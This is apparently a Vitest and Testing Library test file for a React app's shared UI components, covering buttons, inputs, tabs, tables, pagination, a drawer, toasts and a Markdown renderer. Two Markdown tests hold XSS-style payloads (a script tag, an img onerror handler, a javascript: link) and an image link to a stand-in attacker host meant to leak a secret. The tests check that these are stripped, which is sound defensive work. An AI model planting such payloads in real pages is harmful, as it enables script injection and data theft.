import { act, render, screen } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { I18nextProvider } from 'react-i18next';
import { describe, expect, it, vi } from 'vitest';
import { ToastProvider, useToast } from '../../app/providers/ToastProvider';
import i18n from '../../i18n';
import {
  Button,
  Checkbox,
  ConfirmModal,
  Drawer,
  Input,
  Pagination,
  Select,
  Table,
  Tabs,
  Textarea,
  type TableColumn,
} from './index';
import { MarkdownContent } from './MarkdownContent';

function renderWithI18n(ui: React.ReactNode) {
  return render(<I18nextProvider i18n={i18n}>{ui}</I18nextProvider>);
}

describe('Shared UI primitives', () => {
  it('Button handles loading and disabled states', () => {
    renderWithI18n(
      <Button loading onClick={vi.fn()}>
        Saving
      </Button>,
    );
    const btn = screen.getByRole('button', { name: /saving/i });
    expect(btn).toBeDisabled();
    expect(btn).toHaveAttribute('aria-busy', 'true');
  });

  it('Input renders error state and toggles password visibility', async () => {
    const user = userEvent.setup();
    renderWithI18n(
      <Input label="Password" showPasswordToggle error="Weak password" defaultValue="Secret@1" />,
    );
    const input = screen.getByLabelText(/password/i, { selector: 'input' }) as HTMLInputElement;
    expect(input.type).toBe('password');
    expect(input).toHaveAttribute('aria-invalid', 'true');
    expect(screen.getByRole('alert')).toHaveTextContent('Weak password');

    const toggle = screen.getByRole('button', { name: /show password/i });
    await user.click(toggle);
    expect(input.type).toBe('text');
  });

  it('Tabs supports keyboard ArrowRight / ArrowLeft selection', async () => {
    const user = userEvent.setup();
    const onChange = vi.fn();
    renderWithI18n(
      <Tabs
        ariaLabel="Test tabs"
        value="a"
        onChange={onChange}
        items={[
          { value: 'a', label: 'First' },
          { value: 'b', label: 'Second' },
        ]}
      />,
    );
    const first = screen.getByRole('tab', { name: 'First' });
    first.focus();
    await user.keyboard('{ArrowRight}');
    expect(onChange).toHaveBeenCalledWith('b');
  });

  it('Table renders rows and handles empty state', () => {
    const cols: TableColumn<{ id: string; title: string }>[] = [
      { key: 'title', header: 'Title', render: (r) => r.title },
    ];
    const { rerender } = renderWithI18n(
      <Table
        caption="Items"
        columns={cols}
        data={[{ id: '1', title: 'Unit 1' }]}
        keyExtractor={(r) => r.id}
      />,
    );
    expect(screen.getAllByText('Unit 1').length).toBeGreaterThan(0);

    rerender(
      <I18nextProvider i18n={i18n}>
        <Table
          caption="Items"
          columns={cols}
          data={[]}
          keyExtractor={(r) => r.id}
          emptyTitle="Nothing here"
        />
      </I18nextProvider>,
    );
    expect(screen.getByText('Nothing here')).toBeInTheDocument();
  });

  it('ConfirmModal triggers onConfirm and onClose', async () => {
    const user = userEvent.setup();
    const onConfirm = vi.fn();
    const onClose = vi.fn();
    renderWithI18n(
      <ConfirmModal
        open
        onClose={onClose}
        onConfirm={onConfirm}
        title="Confirm delete"
        description="Cannot be undone."
      />,
    );
    await user.click(screen.getByRole('button', { name: /delete/i }));
    expect(onConfirm).toHaveBeenCalledTimes(1);
    await user.click(screen.getByRole('button', { name: /cancel/i }));
    expect(onClose).toHaveBeenCalledTimes(1);
  });

  it('Checkbox renders check icon reveal rule and toggles checked state', async () => {
    const user = userEvent.setup();
    const { container } = renderWithI18n(<Checkbox label="Accept terms" />);
    const checkbox = screen.getByRole('checkbox', { name: /accept terms/i });
    expect(checkbox).not.toBeChecked();
    expect(
      container.querySelector('.peer-checked\\:\\[\\&\\>svg\\]\\:opacity-100 svg'),
    ).toBeTruthy();

    await user.click(checkbox);
    expect(checkbox).toBeChecked();
  });

  it('Select renders options and error state', async () => {
    const user = userEvent.setup();
    renderWithI18n(
      <Select
        label="Track"
        error="Pick a track"
        options={[
          { value: 'py', label: 'Python' },
          { value: 'sql', label: 'SQL' },
        ]}
      />,
    );
    const select = screen.getByLabelText(/track/i) as HTMLSelectElement;
    expect(select).toHaveAttribute('aria-invalid', 'true');
    expect(screen.getByRole('alert')).toHaveTextContent('Pick a track');

    await user.selectOptions(select, 'sql');
    expect(select.value).toBe('sql');
  });

  it('Textarea tracks uncontrolled character count when showCount is enabled', async () => {
    const user = userEvent.setup();
    renderWithI18n(<Textarea label="Notes" showCount maxLength={50} defaultValue="Hi" />);
    expect(screen.getByText('2/50')).toBeInTheDocument();

    const textarea = screen.getByLabelText(/notes/i);
    await user.type(textarea, '!');
    expect(screen.getByText('3/50')).toBeInTheDocument();
  });

  it('Drawer renders open title, content, and triggers onClose', async () => {
    const user = userEvent.setup();
    const onClose = vi.fn();
    renderWithI18n(
      <Drawer open onClose={onClose} title="Lesson Summary" subtitle="Unit 1">
        <p>Short revision summary</p>
      </Drawer>,
    );
    expect(screen.getByRole('heading', { name: 'Lesson Summary' })).toBeInTheDocument();
    expect(screen.getByText('Short revision summary')).toBeInTheDocument();

    await user.click(screen.getByRole('button', { name: /close/i }));
    expect(onClose).toHaveBeenCalledTimes(1);
  });

  it('Pagination guards pageSize <= 0 and switches pages', async () => {
    const user = userEvent.setup();
    const onPageChange = vi.fn();
    const { rerender } = renderWithI18n(
      <Pagination page={1} pageSize={0} totalCount={3} onPageChange={onPageChange} />,
    );
    expect(screen.getByRole('navigation')).toBeInTheDocument();

    rerender(
      <I18nextProvider i18n={i18n}>
        <Pagination page={2} pageSize={10} totalCount={50} onPageChange={onPageChange} />
      </I18nextProvider>,
    );
    await user.click(screen.getByRole('button', { name: '3' }));
    expect(onPageChange).toHaveBeenCalledWith(3);
  });

  it('MarkdownContent strips raw HTML and forces dir="ltr" on code blocks', () => {
    const { container } = renderWithI18n(
      <MarkdownContent
        content={
          'Hello <script>alert(1)</script><img src=x onerror="evil()" />\n\n```python\nx = 1\n```'
        }
      />,
    );
    expect(container.querySelector('script')).toBeNull();
    expect(container.querySelector('img')).toBeNull();
    const pre = container.querySelector('pre');
    expect(pre).toHaveAttribute('dir', 'ltr');
    expect(pre).toHaveTextContent('x = 1');
  });

  it('MarkdownContent blocks unsafe link schemes and external tracking images by default', () => {
    const { container } = renderWithI18n(
      <MarkdownContent
        content={
          '[Click evil](javascript:alert(1)) and [Safe](https://docs.python.org/3/) and ![Leak](https://attacker.example/steal?secret=1)'
        }
      />,
    );
    const links = Array.from(container.querySelectorAll('a'));
    expect(links).toHaveLength(1);
    expect(links[0]).toHaveAttribute('href', 'https://docs.python.org/3/');
    expect(container.textContent).toContain('Click evil');
    expect(container.querySelector('img')).toBeNull();
  });

  it('ToastProvider decrements rate-limit countdown and clears when finished', () => {
    vi.useFakeTimers();
    try {
      function Trigger() {
        const { pushRateLimitToast } = useToast();
        return (
          <button type="button" onClick={() => pushRateLimitToast(2)}>
            Trigger Rate Limit
          </button>
        );
      }

      render(
        <I18nextProvider i18n={i18n}>
          <ToastProvider>
            <Trigger />
          </ToastProvider>
        </I18nextProvider>,
      );

      act(() => {
        screen.getByRole('button', { name: 'Trigger Rate Limit' }).click();
      });
      expect(screen.getByText(/2s/)).toBeInTheDocument();

      act(() => {
        vi.advanceTimersByTime(1000);
      });
      expect(screen.getByText(/1s/)).toBeInTheDocument();

      act(() => {
        vi.advanceTimersByTime(1000);
      });
      expect(screen.queryByText(/wait/i)).not.toBeInTheDocument();
    } finally {
      vi.useRealTimers();
    }
  });
});
